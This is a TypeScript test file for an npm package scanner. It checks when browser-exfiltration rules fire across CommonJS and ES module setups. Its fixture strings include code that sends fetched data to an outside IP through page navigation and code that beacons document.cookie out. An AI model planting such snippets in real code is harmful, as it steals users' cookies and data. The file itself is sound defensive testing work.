import assert from 'node:assert/strict';
import { test } from 'node:test';
import { analyzePackageTarball, scanPackageTarball } from '../src/scanner/package-content.js';
import { fixtureAddress } from './helpers/browser-fixture.js';
import { makeTarball } from './helpers/package-tarball.js';

// Inert parser inputs only. The navigation target is reserved for documentation.
const navigation = 'fetch("/api/previews?id=fiction").then(r => r.json()).then(value => {' +
  'top.location = "http://192.0.2.51/?example=" + encodeURIComponent(value); });';
const beacon = (binding: string, local = 'address') =>
  binding + ' ' + local + ' = ' + JSON.stringify(fixtureAddress) + '; navigator.sendBeacon(' + local + ' + document.cookie);';
const ip = 'content-browser-ip-navigation', cookie = 'content-browser-disclosure';

async function check(content: string, main: string, type: 'commonjs' | 'module', expected?: string, manifestFirst = false) {
  const source = { path: 'package/' + main, content };
  const manifest = { path: 'package/package.json', content: JSON.stringify({ main, type }) };
  const tar = makeTarball(manifestFirst ? [manifest, source] : [source, manifest]);
  const result = analyzePackageTarball(tar);
  assert.equal(result.summary.status, 'complete');
  assert.deepEqual(await scanPackageTarball(tar), result);
  const findings = result.findings.filter(f => f.ruleId.startsWith('content-browser-'));
  assert.deepEqual(findings.map(f => f.ruleId), expected ? [expected] : []);
  if (expected === ip) assert.match(findings[0].message, /^If .*string representation/);
  if (expected) assert.equal(Object.hasOwn(findings[0], 'requiresModule'), false);
}

test('browser checks reject non-disposable resource bindings before the request', async () => {
  for (const kind of ['using', 'await using']) {
    await check(kind + ' unused = 2;' + navigation, 'entry.mjs', 'module');
    await check(beacon(kind), 'entry.mjs', 'module');
  }
  for (const kind of ['const', 'let']) {
    await check(kind + ' unused = 2;' + navigation, 'entry.mjs', 'module', ip);
    await check(beacon(kind), 'entry.mjs', 'module', cookie);
  }
  await check(beacon('var'), 'entry.js', 'commonjs', cookie);
});

test('browser activation respects lexical conflicts only in CommonJS wrappers, in either manifest order', async () => {
  for (const first of [true, false]) {
    for (const [source, rule] of [
      ['let module = [];' + navigation, ip],
      [beacon('const', 'require'), cookie],
    ] as const) {
      await check(source, 'entry.js', 'commonjs', undefined, first);
      await check(source, 'entry.js', 'module', rule, first);
      await check(source, 'entry.cjs', 'module', undefined, first);
      await check(source, 'entry.mjs', 'commonjs', rule, first);
    }
  }
  await check('let unused = [];' + navigation, 'entry.cjs', 'commonjs', ip);
  await check(beacon('var', 'require'), 'entry.cjs', 'commonjs', cookie);
});
